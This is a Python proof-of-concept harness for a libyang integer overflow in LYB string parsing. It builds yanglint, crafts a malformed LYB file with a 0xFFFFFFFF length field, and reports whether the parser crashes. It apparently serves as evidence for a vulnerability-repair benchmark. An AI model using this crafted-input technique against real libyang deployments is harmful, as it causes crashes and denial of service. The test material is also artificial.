"""PoC for CVE-2026-44673 — libyang lyb_read_string integer overflow.

Builds yanglint from /workspace, generates a valid LYB file from the
bundled test data, then patches the string-length field to 0xFFFFFFFF.
On the vulnerable version the null-terminator write at (*str)[0xFFFFFFFF]
causes SIGSEGV (returncode < 0).  On the fixed version lyb_read_string()
rejects the malformed length before malloc and yanglint exits cleanly.

Outputs a JSON evidence object conforming to vulnrepair evidence schema 1.0.
"""

import json
import os
import struct
import subprocess
import sys
import time

WORKSPACE = "/workspace"
BUILD_DIR = os.path.join(WORKSPACE, "build")
YANGLINT = os.path.join(BUILD_DIR, "yanglint")
YANG_MODULE = os.path.join(WORKSPACE, "tests", "yanglint", "modules", "modconfig.yang")
XML_DATA = os.path.join(WORKSPACE, "tests", "yanglint", "data", "modconfig.xml")
TMP_DIR = os.path.join(WORKSPACE, ".tmp")


def emit(outcome, *, elapsed_ms=0.0, detail=""):
    print(
        json.dumps(
            {
                "schema_version": "1.0",
                "harness_ok": True,
                "outcome": outcome,
                "elapsed_ms": round(elapsed_ms, 2),
                "detail": detail,
            }
        )
    )


def run(argv, *, cwd=None, timeout=60, env=None):
    return subprocess.run(
        argv,
        cwd=cwd,
        capture_output=True,
        timeout=timeout,
        env=env,
    )


def build_yanglint():
    os.makedirs(BUILD_DIR, exist_ok=True)
    os.makedirs(TMP_DIR, exist_ok=True)
    env = {**os.environ, "TMPDIR": TMP_DIR}

    cmake_cache = os.path.join(BUILD_DIR, "CMakeCache.txt")
    if not os.path.exists(cmake_cache):
        r = run(
            [
                "cmake", "..",
                "-DCMAKE_BUILD_TYPE=Debug",
                "-DENABLE_TESTS=OFF",
                "-DENABLE_VALGRIND_TESTS=OFF",
                "-DENABLE_PERF_TESTS=OFF",
            ],
            cwd=BUILD_DIR,
            timeout=180,
            env=env,
        )
        if r.returncode != 0:
            return False, "cmake configure failed: " + r.stderr.decode(errors="replace")[:500]

    r = run(["make", "yanglint", "-j2"], cwd=BUILD_DIR, timeout=600, env=env)
    if r.returncode != 0:
        return False, "make yanglint failed: " + r.stderr.decode(errors="replace")[:500]

    if not os.path.isfile(YANGLINT):
        return False, f"yanglint binary not found at {YANGLINT}"

    return True, ""


def generate_valid_lyb(out_path):
    if not os.path.isfile(YANG_MODULE):
        return False, f"YANG module not found: {YANG_MODULE}"
    if not os.path.isfile(XML_DATA):
        return False, f"XML test data not found: {XML_DATA}"

    r = run([YANGLINT, "-f", "lyb", "-o", out_path, YANG_MODULE, XML_DATA])
    if r.returncode != 0:
        return False, "LYB generation failed: " + r.stderr.decode(errors="replace")[:200]
    return True, ""


def craft_malicious_lyb(valid_path, out_path):
    with open(valid_path, "rb") as f:
        data = bytearray(f.read())

    needle = b"modconfig"
    idx = data.find(needle)
    if idx < 4:
        return False, "Could not locate 'modconfig' string in LYB file"

    struct.pack_into("<I", data, idx - 4, 0xFFFFFFFF)

    with open(out_path, "wb") as f:
        f.write(data)
    return True, ""


def main():
    t0 = time.perf_counter()

    ok, msg = build_yanglint()
    if not ok:
        elapsed = (time.perf_counter() - t0) * 1000
        emit("harness_error", elapsed_ms=elapsed, detail=msg)
        return

    valid_lyb = os.path.join(TMP_DIR, "valid_cve_2026_44673.lyb")
    crash_lyb = os.path.join(TMP_DIR, "crash_cve_2026_44673.lyb")

    ok, msg = generate_valid_lyb(valid_lyb)
    if not ok:
        elapsed = (time.perf_counter() - t0) * 1000
        emit("harness_error", elapsed_ms=elapsed, detail=msg)
        return

    ok, msg = craft_malicious_lyb(valid_lyb, crash_lyb)
    if not ok:
        elapsed = (time.perf_counter() - t0) * 1000
        emit("harness_error", elapsed_ms=elapsed, detail=msg)
        return

    r = run([YANGLINT, "-f", "xml", YANG_MODULE, crash_lyb], timeout=30)
    elapsed = (time.perf_counter() - t0) * 1000

    if r.returncode < 0:
        sig = -r.returncode
        emit("vulnerable", elapsed_ms=elapsed, detail=f"yanglint killed by signal {sig} (SIGSEGV)")
    else:
        emit("clean", elapsed_ms=elapsed, detail=f"yanglint exited {r.returncode} (no crash — likely fixed)")


if __name__ == "__main__":
    main()
